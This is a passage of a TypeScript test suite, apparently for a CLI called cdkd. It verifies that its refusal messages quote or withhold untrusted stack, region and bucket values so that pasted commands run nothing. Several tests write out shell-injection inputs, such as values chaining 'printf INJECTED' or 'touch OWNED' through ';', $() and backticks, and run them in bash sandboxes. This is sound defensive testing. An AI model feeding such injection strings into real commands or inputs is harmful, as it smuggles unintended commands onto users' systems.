          expect(text).toContain(
            'the stack name or region above is too long to name in a command, so ' + HINT
          );
          expect(text).not.toContain('did not render exactly');
        }
        const mixed = malformedOrphanResourcePropertiesRefusalMessage('S ', over, ['A']);
        expect(mixed).toContain('the stack name or region above did not render exactly');
        expect(mixed).not.toContain('too long to name in a command');
        const reverse = malformedOrphanResourcePropertiesRefusalMessage(over, 'us-east-1 ', ['A']);
        expect(reverse).toContain('the stack name or region above did not render exactly');
        expect(reverse).not.toContain('too long to name in a command');
      });

      it('holds a region at ITS prose cap (128), not the stack-ref cap (go-to-k/cdkd#3973 R2)', () => {
        const named = malformedOrphanResourcePropertiesRefusalMessage('S', 'r'.repeat(128), ['A']);
        expect(dropOf(named)).toBe(`cdkd state orphan S --stack-region ${'r'.repeat(128)}`);
        for (const len of [129, 200, 1152]) {
          const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'r'.repeat(len), ['A']);
          expect(dropOf(text), String(len)).toBe("cdkd state orphan '<stack>' --stack-region '<region>'");
          expect(inspectOf(text), String(len)).toBe(
            "cdkd state show '<stack>' --stack-region '<region>' --json"
          );
          expect(text).toContain('the stack name or region above is too long to name in a command');
          expect(text).not.toContain('r'.repeat(129));
        }
      });

      it('still NAMES a short value ending in ..., which is not a cut (go-to-k/cdkd#3973 o4)', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('abc...', 'us-east-1', ['A']);
        expect(dropOf(text)).toBe('cdkd state orphan abc... --stack-region us-east-1');
        expect(text).not.toContain('too long to name');
      });

      it('pastes nothing runnable from the remedy sentence and its command lines, named or withheld', () => {
        const cases: Array<{ name: string; text: string }> = [];
        for (const { value } of PASTE_PAYLOADS) {
          for (const name of [value, `-${value}`]) {
            cases.push({
              name,
              text: malformedOrphanResourcePropertiesRefusalMessage(name, 'us-east-1', ['A']),
            });
          }
        }
        withPasteDir((dir) => {
          for (const { name, text } of cases) {
            const expected = "'<stack>'";
            expect(dropOf(text), name).toBe(
              `cdkd state orphan ${expected} --stack-region us-east-1`
            );
            expect(inspectOf(text), name).toBe(
              `cdkd state show ${expected} --stack-region us-east-1 --json`
            );
            const at = text.indexOf('No state was written');
            expect(at, text).toBeGreaterThan(-1);
            expect(spansThatRun(text.slice(at), dir), text).toEqual([]);
          }
        });
      }, 120_000);
    });

    // One case per builder keeps each inside the harness's 120 s bound.
    for (const [name, build] of [
      ['properties', malformedOrphanResourcePropertiesRefusalMessage],
      ['entries', malformedOrphanResourceEntriesRefusalMessage],
      ['attributes', malformedOrphanResourceAttributesRefusalMessage],
      ['orphan records', malformedOrphanRecordsRefusalMessage],
      ['orphan records (destroy)', malformedOrphanRecordsForDestroyRefusalMessage],
      ['orphans list', malformedOrphansForOrphanRefusalMessage],
    ] as const) {
      it(`${name}: holes a payload name or region and runs nothing, pasted WHOLE (go-to-k/cdkd#4205)`, () => {
        const cases: Array<{ label: string; text: string }> = [];
        for (const { label, value } of PASTE_PAYLOADS) {
          const legacy = build(value, undefined, ['A']);
          expect(dropOf(legacy), `${label} legacy`).toBe("cdkd state orphan '<stack>'");
          const asName = build(value, 'us-east-1', ['A']);
          expect(dropOf(asName), `${label} name`).toBe(
            "cdkd state orphan '<stack>' --stack-region us-east-1"
          );
          const asRegion = build('S', value, ['A']);
          expect(dropOf(asRegion), `${label} region`).toBe(
            "cdkd state orphan '<stack>' --stack-region '<region>'"
          );
          cases.push(
            { label: `${label} legacy`, text: legacy },
            { label: `${label} name`, text: asName },
            { label: `${label} region`, text: asRegion }
          );
        }
        withPasteDir((dir) => {
          for (const { label, text } of cases) expect(spansThatRun(text, dir), label).toEqual([]);
        });
      }, 120_000);
    }

    describe('every orphanRefusal builder says the drop is not available for a -name (go-to-k/cdkd#3973 R3)', () => {
      const REMEDY =
        "Two ways out need no CDK app: repair the record by hand, or drop it whole with the 'Drop " +
        "the record' command below, which leaves the live AWS resources standing";
      const RETRACT =
        " — but the stack name above begins with a '-', which 'cdkd state orphan' could parse " +
        'as an option, so that second way is not available for this record: repair it by hand, ' +
        "and do NOT fill the 'Drop the record' command's stack hole with that name.";
      const ORPHANS_CAVEAT =
        "; it also discards the 'orphans' list, the only record of resources an earlier failed " +
        'deploy left live in AWS';
      for (const [label, build, caveat] of [
        ['properties', () => malformedOrphanResourcePropertiesRefusalMessage('--all', 'us-east-1', ['A']), ''],
        ['entries', () => malformedOrphanResourceEntriesRefusalMessage('--all', 'us-east-1', ['A']), ''],
        ['attributes', () => malformedOrphanResourceAttributesRefusalMessage('--all', 'us-east-1', ['A']), ''],
        ['orphan records', () => malformedOrphanRecordsRefusalMessage('--all', 'us-east-1', ['A']), ORPHANS_CAVEAT],
        ['orphan records (destroy)', () => malformedOrphanRecordsForDestroyRefusalMessage('--all', 'us-east-1', ['A']), ORPHANS_CAVEAT],
        ['orphans list (container)', () => malformedOrphansForOrphanRefusalMessage('--all', 'us-east-1', undefined), ORPHANS_CAVEAT],
        ['orphans list (records)', () => malformedOrphansForOrphanRefusalMessage('--all', 'us-east-1', ['A']), ORPHANS_CAVEAT],
      ] as const) {
        it(label, () => {
          const text = build();
          expect(text).toContain(REMEDY + caveat + RETRACT);
          expect(text).not.toContain('remove the record by hand');
          expect(dropOf(text)).toBe("cdkd state orphan '<stack>' --stack-region us-east-1");
        });
      }
    });

    it('withholds the label-spelling forgery go-to-k/cdkd#3523 characterised, and `It\'s Legacy` with it (go-to-k/cdkd#4205)', () => {
      const FORGED = 'Drop the record: cdkd state orphan prod --stack-region us-east-1 --yes';
      for (const withheld of [FORGED, "It's Legacy"]) {
        const text = malformedOrphanResourcePropertiesRefusalMessage(withheld, 'us-east-1', ['A']);
        expect(dropOf(text), withheld).toBe("cdkd state orphan '<stack>' --stack-region us-east-1");
        expect(text, withheld).toContain(`the stack name or region above ${SHELL_ACTIVE_WHY}`);
        expect(text, withheld).not.toContain('did not render exactly');
        expect(text, withheld).toMatch(
          /^Inspect the record: cdkd state show '<stack>' --stack-region us-east-1 --json$/m
        );
      }
      const healthy = malformedOrphanResourcePropertiesRefusalMessage('Parent~Child', 'us-east-1', ['A']);
      expect(dropOf(healthy)).toBe("cdkd state orphan 'Parent~Child' --stack-region us-east-1");
    });

    it('shell-quotes an exact region in BOTH arms, and the hint carries the recovery flags', () => {
      const sub = malformedOrphanResourcePropertiesRefusalMessage('S', 'us~east', ['A']);
      expect(dropOf(sub)).toBe("cdkd state orphan S --stack-region 'us~east'");
      expect(dropOf(malformedOrphanResourcePropertiesRefusalMessage('S', "it's", ['A']))).toBe(
        "cdkd state orphan '<stack>' --stack-region '<region>'"
      );
      const tpl = malformedOrphanResourcePropertiesRefusalMessage('S ', 'us~east', ['A'], {
        profile: 'prod',
        stateBucket: 'b',
        statePrefix: 'x',
      });
      expect(dropOf(tpl)).toBe(
        "cdkd state orphan \'<stack>\' --stack-region 'us~east' --profile prod --state-bucket b --state-prefix x"
      );
      expect(tpl).toContain(HINT);
      expect(tpl).toMatch(
        /^Find the exact name: cdkd state list --json --profile prod --state-bucket b --state-prefix x$/m
      );
    });

    describe('the residual fences (go-to-k/cdkd#3439)', () => {
      it('never re-admits "shell-quote them", the wording that re-opens go-to-k/cdkd#3360', () => {
        for (const [name, region] of [
          ['prod-api ', undefined],
          ['prod-api ', 'us-east-1'],
          ['S', 'us-east-1 '],
        ] as const) {
          const text = malformedOrphanResourcePropertiesRefusalMessage(name, region, ['A']);
          expect(text, JSON.stringify([name, region])).toContain(HINT_HOW);
          expect(text, JSON.stringify([name, region])).not.toContain('shell-quote them');
        }
      });

      it('keeps the sentence POINTING at the location lines it promises', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
          stateBucket: 'b1',
          statePrefix: 'custom',
        });
        expect(text).toContain("the 'Object key' line below names it");
        expect(text).toContain("in the bucket on the 'State bucket' line below");
        expect(lineValue(text, 'Object key')).toBe('custom/S/state.json');
        expect(lineValue(text, 'State bucket')).toBe('b1');
      });

      it('prints NO location line it did not promise, and none at all without a context', () => {
        const bare = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A']);
        expect(lineValue(bare, 'State bucket')).toBeUndefined();
        expect(bare).toContain("in the state bucket ('cdkd state info' names it)");
        expect(lineValue(bare, 'Object key')).toBe("'<prefix>/S/state.json'");
      });

      it('treats an EMPTY bucket as no bucket, the way the flags do', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
          stateBucket: '',
        });
        expect(lineValue(text, 'State bucket')).toBeUndefined();
        expect(text).toContain("in the state bucket ('cdkd state info' names it)");
        expect(text).not.toContain("State bucket: ''");
        const emptyPrefix = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
          stateBucket: 'b1',
          statePrefix: '',
        });
        expect(lineValue(emptyPrefix, 'Object key')).toBe('/S/state.json');
      });

      it('renders an EMPTY stack name as no identity at all, in every line', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('', 'us-east-1', ['A']);
        expect(lineValue(text, 'Inspect the record')).toBe(
          "cdkd state show '<stack>' --stack-region '<region>' --json"
        );
        expect(lineValue(text, 'Drop the record')).toBe(
          "cdkd state orphan '<stack>' --stack-region '<region>'"
        );
        expect(text).toBe(
          malformedOrphanResourcePropertiesRefusalMessage(undefined, 'us-east-1', ['A'])
        );
      });

      it('says a RECOVERY fragment is a hole, which no identity clause covers', () => {
        const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'], {
          stateBucket: 'b1',
          statePrefix: 'pre\u001b[31m',
        });
        expect(lineValue(text, 'Drop the record')).toContain("--state-prefix '<prefix>'");
        expect(text).toContain('so the command lines below print a quoted hole in its place');
        const legacy = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
          stateBucket: 'b1',
          statePrefix: 'pre\u001b[31m',
        });
        expect(lineValue(legacy, 'Object key')).toBe("'<prefix>/S/state.json'");
        expect(legacy).toContain("the key shows the hole '<prefix>' where it belongs");
        expect(legacy).not.toMatch(/[^']<prefix>[^']/);
        expect(legacy).not.toContain("Its prefix is 'cdkd' unless");
        expect(text).not.toContain(HINT);
        const clean = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'], {
          stateBucket: 'b1',
          statePrefix: 'pre',
        });
        expect(clean).not.toContain('print a quoted hole in its place');
      });
    });

    it('qualifies a substituted command with the caller profile, bucket and non-default prefix', () => {
      const recovery = { profile: 'prod', stateBucket: 'cdkd-state-1', statePrefix: 'cdkd' };
      const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'], recovery);
      expect(dropOf(text)).toBe(
        'cdkd state orphan S --stack-region us-east-1 --profile prod --state-bucket cdkd-state-1'
      );
      const custom = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
        ...recovery,
        statePrefix: 'custom',
      });
      expect(dropOf(custom)).toBe(
        'cdkd state orphan S --profile prod --state-bucket cdkd-state-1 --state-prefix custom'
      );
      expect(lineValue(custom, 'Object key')).toBe('custom/S/state.json');
      expect(lineValue(custom, 'State bucket')).toBe('cdkd-state-1');
      expect(custom).not.toContain('<prefix>');
      expect(custom).not.toContain("unless --state-prefix was given");
      const quoted = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
        stateBucket: "it's",
        statePrefix: 'cdkd',
      });
      expect(dropOf(quoted)).toBe("cdkd state orphan S --state-bucket '<bucket>'");
      expect(quoted).toContain("the '--state-bucket' value this run was given is not a plain identifier");
      expect(lineValue(quoted, 'Object key')).toBe('cdkd/S/state.json');
      expect(lineValue(quoted, 'State bucket')).toBeUndefined();
      expect(quoted).not.toContain("it's");
      const empty = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
        ...recovery,
        statePrefix: '',
      });
      expect(dropOf(empty)).toBe(
        "cdkd state orphan S --profile prod --state-bucket cdkd-state-1 --state-prefix ''"
      );
      expect(lineValue(empty, 'Object key')).toBe('/S/state.json');
      expect(lineValue(empty, 'State bucket')).toBe('cdkd-state-1');
      expect(empty).not.toContain("unless --state-prefix was given");
      const withheld = malformedOrphanResourcePropertiesRefusalMessage('S ', undefined, ['A'], recovery);
      expect(dropOf(withheld)).toBe(
        'cdkd state orphan \'<stack>\' --profile prod --state-bucket cdkd-state-1'
      );
      expect(lineValue(withheld, 'State bucket')).toBe('cdkd-state-1');
      expect(lineValue(withheld, 'Object key')).toBeUndefined();
    });

    it('gates the cdkd state show line with the drop command, so one message cannot disagree with itself', () => {
      const recovery = { profile: 'prod', stateBucket: 'b', statePrefix: 'cdkd' };
      const inspectOf = (text: string): string => {
        const m = /^Inspect the record: (cdkd state show .*)$/m.exec(text);
        expect(m, 'the inspect line is no longer rendered in the expected shape').not.toBeNull();
        return m![1]!;
      };
      const long = 'L'.repeat(200);
      expect(
        inspectOf(malformedOrphanResourcePropertiesRefusalMessage(long, 'us-east-1', ['A'], recovery))
      ).toBe(`cdkd state show ${long} --stack-region us-east-1 --json --profile prod --state-bucket b`);
      for (const name of ['prod-api ', 'S\u001b[31m', 'q'.repeat(STACK_REF_MAX_CODE_POINTS + 1)]) {
        const text = malformedOrphanResourcePropertiesRefusalMessage(name, 'us-east-1', ['A'], recovery);
        expect(inspectOf(text), JSON.stringify(name)).toBe(
          'cdkd state show \'<stack>\' --stack-region us-east-1 --json --profile prod --state-bucket b'
        );
        expect(text, JSON.stringify(name)).not.toContain('cdkd state show prod-api');
        expect(dropOf(text), JSON.stringify(name)).toBe(
          'cdkd state orphan \'<stack>\' --stack-region us-east-1 --profile prod --state-bucket b'
        );
      }
      const padded = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1 ', ['A']);
      expect(inspectOf(padded)).toBe('cdkd state show \'<stack>\' --stack-region \'<region>\' --json');
      expect(dropOf(padded)).toBe('cdkd state orphan \'<stack>\' --stack-region \'<region>\'');
    });

    it("renders an EMPTY region exactly as an absent one — the WHOLE message, not one clause", () => {
      const recovery = { profile: 'prod', stateBucket: 'b', statePrefix: 'custom' };
      for (const name of ['S', 'prod-api ', undefined]) {
        expect(
          malformedOrphanResourcePropertiesRefusalMessage(name, '', ['A'], recovery),
          JSON.stringify(name)
        ).toBe(malformedOrphanResourcePropertiesRefusalMessage(name, undefined, ['A'], recovery));
      }
      expect(
        lineValue(malformedOrphanResourcePropertiesRefusalMessage('S', '', ['A']), 'Object key')
      ).toBe("'<prefix>/S/state.json'");
    });

    it("keeps the `''` region AND stack-name floors in both helpers that read them (structural)", () => {
      // Source fence: builders normalise `''` at entry, so no rendered message can observe these
      // floors.
      for (const fn of ['function dropRecordCommand(', 'function withheldVerdict(']) {
        const src = familyCodeDeclaring(fn);
        const at = src.indexOf(fn);
        expect(at, `${fn} was renamed; this fence reads nothing`).toBeGreaterThan(-1);
        const body = src.slice(at, src.indexOf('\n}\n', at));
        expect(body, `${fn} no longer floors an empty region to absent`).toMatch(
          /region === '' \? undefined/
        );
        expect(body, `${fn} no longer floors an empty stack name`).toMatch(
          /if \(stackName === undefined \|\| stackName === ''\) (return |\{)/
        );
      }
      const src = familyCodeDeclaring('function orphanInspectClause(');
      const clause = src.slice(
        src.indexOf('function orphanInspectClause('),
        src.indexOf('\n}\n', src.indexOf('function orphanInspectClause('))
      );
      expect(clause, 'orphanInspectClause was renamed; this fence reads nothing').not.toBe('');
      expect(clause, 'orphanInspectClause no longer floors an empty stack name').toMatch(
        /if \(stackName === undefined \|\| stackName === ''\) (return |\{)/
      );
    });

    it('prints an ALTERED account fragment as a hole, never as its sanitized text and never omitted', () => {
      const esc = '\u001b[31m';
      const text = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
        profile: `prod${esc}`,
        stateBucket: `bucket${esc}`,
        statePrefix: `pre${esc}`,
      });
      expect(dropOf(text)).toBe(
        'cdkd state orphan S --profile \'<profile>\' --state-bucket \'<bucket>\' --state-prefix \'<prefix>\''
      );
      expect(text).not.toContain(HINT);
      expect(lineValue(text, 'Object key')).toBe("'<prefix>/S/state.json'");
      expect(lineValue(text, 'State bucket')).toBeUndefined();
      expect(text).toContain("in the state bucket ('cdkd state info' names it).");
      expect(text).not.toContain('\u001b');
      for (const [field, hole] of [
        ['profile', '--profile \'<profile>\''],
        ['stateBucket', '--state-bucket \'<bucket>\''],
      ] as const) {
        for (const empty of [' ', '\u001b']) {
          const t = malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], {
            [field]: empty,
          });
          expect(dropOf(t), `${field}=${JSON.stringify(empty)}`).toBe(`cdkd state orphan S ${hole}`);
        }
      }
      const keyed = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'], {
        profile: `prod${esc}`,
      });
      expect(keyed).toContain(
        'Inspect the record: cdkd state show S --stack-region us-east-1 --json --profile \'<profile>\''
      );
    });

    it('prints every command LAST and UNWRAPPED, so no quoted value can break out of a prose quote', () => {
      const hostile = "b; printf INJECTED; #";
      const recovery = { stateBucket: hostile, statePrefix: 'cdkd' };
      for (const [name, region, labels] of [
        ['S', 'us-east-1', ['Drop the record', 'Inspect the record']],
        ['S ', 'us-east-1', ['Drop the record', 'Find the exact name', 'Inspect the record']],
        ['S', undefined, ['Drop the record', 'Object key']],
        ['S ', undefined, ['Drop the record', 'Find the exact name']],
      ] as const) {
        const text = malformedOrphanResourcePropertiesRefusalMessage(name, region, ['A'], recovery);
        const lines = text.split('\n');
        expect(lines.slice(1).map((l) => l.slice(0, l.indexOf(': '))), JSON.stringify(name)).toEqual([
          ...labels,
        ]);
        for (const line of lines.slice(1)) {
          if (line.startsWith('Object key: ')) {
            expect(line).toBe('Object key: cdkd/S/state.json');
          } else {
            expect(line.endsWith(`--state-bucket '<bucket>'`), line).toBe(true);
          }
        }
      }
      for (const context of [recovery, undefined]) {
        for (const [name, region] of [
          ['S', 'us-east-1'],
          ['S ', 'us-east-1'],
          ['S', undefined],
          ['S ', undefined],
          [undefined, undefined],
        ] as const) {
          const label = `${String(name)}/${String(region)}/${context === undefined ? 'bare' : 'recovery'}`;
          const prose = malformedOrphanResourcePropertiesRefusalMessage(
            name,
            region,
            ['A'],
            context
          ).split('\n')[0]!;
          expect(prose, label).not.toMatch(/cdkd state (orphan|show|list) /);
          expect(prose, label).not.toMatch(/--(state-bucket|profile|state-prefix|stack-region) /);
          expect(prose, label).not.toContain('printf');
        }
      }
    });

    it('pastes every hole-bearing command as literal arguments — no redirection, no file created', () => {
      const words = (line: string): string[] => {
        const out: string[] = [];
        let cur = '';
        let inWord = false;
        for (let i = 0; i < line.length; i++) {
          const c = line[i]!;
          if (c === "'") {
            const end = line.indexOf("'", i + 1);
            cur += line.slice(i + 1, end);
            i = end;
            inWord = true;
          } else if (c === '\\') {
            cur += line[++i] ?? '';
            inWord = true;
          } else if (c === ' ') {
            if (inWord) out.push(cur);
            cur = '';
            inWord = false;
          } else {
            cur += c;
            inWord = true;
          }
        }
        if (inWord) out.push(cur);
        return out;
      };
      const recovery = { profile: 'prod', stateBucket: 'realbucket', statePrefix: 'custom' };
      const altered = { profile: 'prod\u001b', stateBucket: 'b\u001b', statePrefix: 'p\u001b' };
      const messages = [
        malformedOrphanResourcePropertiesRefusalMessage(undefined, undefined, ['A'], recovery),
        malformedOrphanResourcePropertiesRefusalMessage('S ', undefined, ['A'], recovery),
        malformedOrphanResourcePropertiesRefusalMessage('S ', 'us-east-1', ['A'], recovery),
        malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1 ', ['A'], recovery),
        malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A'], altered),
        malformedOrphanResourcePropertiesRefusalMessage('S', undefined, ['A'], altered),
      ];
      const lines = messages
        .flatMap((m) => m.split('\n').slice(1))
        .filter((l) => /^(Drop the record|Find the exact name|Inspect the record): /.test(l))
        .map((l) => l.slice(l.indexOf(': ') + 2))
        .filter((l) => /<(stack|region|profile|bucket|prefix)>/.test(l));
      expect(lines.length).toBeGreaterThanOrEqual(messages.length);
      const dir = mkdtempSync(join(tmpdir(), 'cdkd-hole-paste-'));
      try {
        for (const f of ['stack', 'region', 'profile', 'bucket', 'prefix']) {
          writeFileSync(join(dir, f), 'decoy\n');
        }
        const before = readdirSync(dir).sort();
        for (const line of lines) {
          const r = spawnSync('bash', ['-c', `cdkd() { printf '%s\\n' "$@"; }; ${line}`], {
            cwd: dir,
            encoding: 'utf8',
          });
          expect(r.status, `${line}\n${r.stderr}`).toBe(0);
          expect(r.stdout.split('\n').slice(0, -1), line).toEqual(words(line).slice(1));
          expect(readdirSync(dir).sort(), line).toEqual(before);
        }
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    }, 30_000);

    /**
     * logicalIds are deliberately not injected: JSON double quotes do not stop backticks from
     * running.
     */
    it('runs NO value from any pasted line, sentence or clause of the message', () => {
      const payload = 'touch OWNED';
      const carriers = [
        (v: string) => `${v}; ${payload}; #`,
        (v: string) => `${v}$(${payload})`,
        (v: string) => `${v}\`${payload}\``,
        (v: string) => `${v}"; ${payload}; #`,
      ];
      const messages: string[] = [];
      const injected: string[] = [];
      for (const carry of carriers) {
        const recovery = {
          profile: carry('p'),
          stateBucket: carry('v'),
          statePrefix: carry('x'),
        };
        injected.push(recovery.profile, recovery.stateBucket, recovery.statePrefix);
        const holed = { ...recovery, statePrefix: `x\u001b[31m` };
        for (const ctx of [recovery, holed]) {
          for (const region of [undefined, 'us-east-1']) {
            messages.push(
              malformedOrphanResourcePropertiesRefusalMessage(carry('s'), region, ['A'], ctx)
            );
          }
        }
        for (const name of [carry('s'), `${carry('s')} `]) {
          injected.push(name);
          for (const region of [undefined, 'us-east-1', carry('r')]) {
            if (region !== undefined && region !== 'us-east-1') injected.push(region);
            messages.push(
              malformedOrphanResourcePropertiesRefusalMessage(name, region, ['A'], recovery)
            );
          }
        }
      }
      // Exempt only what the splitter cuts from one value alone; a containment test hides raw or
      // trimmed leaks.
      const splitterArtifacts = new Set(injected.flatMap((v) => v.split(/: | — |[()]/)));
      const insideOneValue = (seg: string): boolean => seg !== '' && splitterArtifacts.has(seg);
      const segments = new Set<string>();
      for (const m of messages) {
        for (const line of m.split('\n')) {
          segments.add(line);
          for (const sentence of line.split(/(?<=[.!?])\s+/)) {
            segments.add(sentence);
            // Split on parentheses too: an unbalanced one aborts the line before bash reaches the
            // value.
            for (const clause of sentence.split(/: | — |[()]/)) {
              if (!insideOneValue(clause)) segments.add(clause);
            }
          }
        }
      }
      // These floors prove the finer splits still happen; line-level splitting alone is vacuous.
      expect(segments.size).toBeGreaterThan(70);
      expect(
        [...segments].filter((s) => s !== '' && !/[.\n]/.test(s)).length,
        'the clause split degenerated'
      ).toBeGreaterThan(40);
      const interiors = messages.flatMap((m) =>
        [...m.matchAll(/\(([^()]+)\)/g)].map((match) => match[1]!)
      );
      expect(interiors.length, 'no parenthetical to check the split against').toBeGreaterThan(0);
      for (const interior of interiors) {
        if (insideOneValue(interior)) continue;
        expect(segments.has(interior), `the paren split missed ${JSON.stringify(interior)}`).toBe(
          true
        );
      }
      const dir = mkdtempSync(join(tmpdir(), 'cdkd-prose-paste-'));
      try {
        // Decoy files and a directory snapshot catch redirection; the sentinel only catches
        // execution.
        for (const f of ['stack', 'region', 'profile', 'bucket', 'prefix', 'json']) {
          writeFileSync(join(dir, f), 'decoy\n');
        }
        const before = readdirSync(dir).sort();
        for (const seg of segments) {
          spawnSync('bash', ['-c', `cdkd() { :; }; ${seg}`], { cwd: dir, encoding: 'utf8' });
          expect(readdirSync(dir).sort(), seg).toEqual(before);
        }
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    }, 60_000);

    it('qualifies the NO-IDENTITY templates too — the identity is the hole, not the account', () => {
      const recovery = { profile: 'prod', stateBucket: 'b', statePrefix: 'custom' };
      for (const name of [undefined, ''] as const) {
        const text = malformedOrphanResourcePropertiesRefusalMessage(name, undefined, ['A'], recovery);
        expect(dropOf(text), String(name)).toBe(
          'cdkd state orphan \'<stack>\' --stack-region \'<region>\' --profile prod --state-bucket b --state-prefix custom'
        );
        expect(text, String(name)).toContain(
          'Inspect the record: cdkd state show \'<stack>\' --stack-region \'<region>\' --json ' +
            '--profile prod --state-bucket b --state-prefix custom'
        );
      }
    });

    it('shell-quotes the inspect line and carries a non-default or EMPTY prefix on it', () => {
      const inspect = (name: string, region: string, prefix: string): string =>
        /^Inspect the record: (cdkd state show .*)$/m.exec(
          malformedOrphanResourcePropertiesRefusalMessage(name, region, ['A'], {
            stateBucket: 'b',
            statePrefix: prefix,
          })
        )![1]!;
      expect(inspect('Parent~Child', 'us~east', 'custom')).toBe(
        "cdkd state show 'Parent~Child' --stack-region 'us~east' --json --state-bucket b --state-prefix custom"
      );
      expect(inspect("It's Stack", "it's", 'custom')).toBe(
        "cdkd state show '<stack>' --stack-region '<region>' --json --state-bucket b --state-prefix custom"
      );
      expect(inspect('S', 'us-east-1', '')).toBe(
        "cdkd state show S --stack-region us-east-1 --json --state-bucket b --state-prefix ''"
      );
    });
  });

  it('does not claim a lock would be taken — one is already held when it raises', () => {
    const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ['A']);
    expect(text).not.toContain('take a lock');
    expect(text).toContain('Continuing would rewrite, save, and report success');
  });

  it('names every surviving damaged record up to the cap, with a count', () => {
    const ids = Array.from({ length: 7 }, (_, i) => `Torn${i}`);
    const text = malformedOrphanResourcePropertiesRefusalMessage('S', 'us-east-1', ids);
    expect(text).toContain('holds 7 resource record(s)');
    expect(text).toContain('Torn4');
    expect(text).not.toContain('Torn5');
    expect(text).toContain('and 2 more');
  });
});

describe('the properties-container guards dominate their reads (issue go-to-k/cdkd#3191)', () => {
  const CALCULATOR = 'src/analyzer/diff-calculator/calculate-diff.ts';
  const DIFF_LOAD = 'src/cli/commands/diff-recursive.ts';

  it(`${CALCULATOR} REFUSES, above its first properties read`, () => {
    const src = code(CALCULATOR);
    const refusalAt = src.indexOf('refuseMalformedResourceProperties(');
    expect(
      refusalAt,
      `${CALCULATOR} no longer refuses an unreadable properties bag. Every cdkd deploy diff ` +
        `enters here, and an unreadable bag reads as a resource whose declared properties are ` +
        `all missing — a REPLACEMENT of the live resource for a create-only one.`
    ).toBeGreaterThan(-1);
    const derefAt = 'currentProperties: currentResource.properties';
    const derefIndex = src.indexOf(derefAt);
    expect(
      derefIndex,
      `${CALCULATOR} no longer contains its first properties read \`${derefAt}\`; this fence's ` +
        `anchor is stale and it is no longer checking dominance.`
    ).toBeGreaterThan(-1);
    expect(
      refusalAt,
      `${CALCULATOR} refuses AFTER its first \`currentResource.properties\` read, so the ` +
        `comparison it protects already ran — the exact shape go-to-k/cdkd#3018's first cut ` +
        `shipped.`
    ).toBeLessThan(derefIndex);
    const everyRead = [...src.matchAll(/currentResource\.properties/g)].map((m) => m.index ?? -1);
    expect(everyRead.length, `${CALCULATOR} no longer reads currentResource.properties`).toBeGreaterThanOrEqual(5);
    expect(
      Math.min(...everyRead),
      `${CALCULATOR} reads \`currentResource.properties\` BEFORE the refusal. The anchor below ` +
        `is the first read as of go-to-k/cdkd#3191; a read added above the guard is the same ` +
        `defect one line earlier.`
    ).toBeGreaterThan(refusalAt);
    expect(
      src,
      `${CALCULATOR}'s refusal is no longer an unconditional statement — a guard behind an ` +
        `\`if\` runs on the caller's terms rather than on the record's.`
    ).toMatch(/\n\s*refuseMalformedResourceProperties\(/);
    expect(
      src,
      `${CALCULATOR} passes an identity to the refusal. The only one in reach is ` +
        `\`currentState.stackName\` / \`.region\`, fields of the record being declared ` +
        `malformed — a planted pair names a different, healthy stack.`
    ).toContain(
      'refuseMalformedResourceProperties(currentState, undefined, undefined, refusalRecovery)'
    );
    expect(
      src.includes('repairMalformedResourcePropertiesForReadOnly'),
      `${CALCULATOR} repairs instead of refusing. Measured on this tree, a bag repaired to {} ` +
        `reaches the SAME requiresReplacement verdict as the torn one, so the repair ` +
        `reproduces the data loss rather than avoiding it.`
    ).toBe(false);
  });

  it(`${DIFF_LOAD} REPAIRS — cdkd diff persists nothing and must still report`, () => {
    const src = code(DIFF_LOAD);
    const repairAt = src.indexOf('repairMalformedResourcePropertiesForReadOnly(');
    expect(
      repairAt,
      `${DIFF_LOAD} no longer repairs an unreadable properties bag at the load, so cdkd diff ` +
        `inherits the calculator's refusal and stops reporting on the record a user runs it to ` +
        `inspect.`
    ).toBeGreaterThan(-1);
    expect(
      src.includes('malformedResourcePropertiesWarning('),
      `${DIFF_LOAD} repairs silently; the preview it then prints is wrong in a way nothing says.`
    ).toBe(true);
    const bagRepairAt = src.indexOf('repairMalformedResourcesForReadOnly(');
    expect(
      bagRepairAt,
      `${DIFF_LOAD} no longer repairs the resources bag; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    expect(
      bagRepairAt,
      `${DIFF_LOAD} repairs the properties bags BEFORE the resources bag, so a record damaged ` +
        `at the root walks no entries and the per-entry warning never fires.`
    ).toBeLessThan(repairAt);

    const spliceAt = src.indexOf('...plan.adopted');
    expect(
      spliceAt,
      `${DIFF_LOAD} no longer splices adopted orphan records; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    const secondRepairAt = src.indexOf('repairMalformedResourcePropertiesForReadOnly(', repairAt + 1);
    expect(
      secondRepairAt,
      `${DIFF_LOAD} repairs the properties bags only once. The rollback-orphan splice adds ` +
        `records from \`state.orphans[].state\`, which the load never walked, so a torn one ` +
        `reaches calculateDiff and ABORTS cdkd diff with the deploy's refusal.`
    ).toBeGreaterThan(spliceAt);
  });

  const ORPHAN = 'src/cli/commands/orphan.ts';

  it(`${ORPHAN} REFUSES, above the rewrite walk that persists the bag`, () => {
    const src = code(ORPHAN);
    const refusalAt = src.indexOf('refuseMalformedResourcePropertiesForOrphan(');
    expect(
      refusalAt,
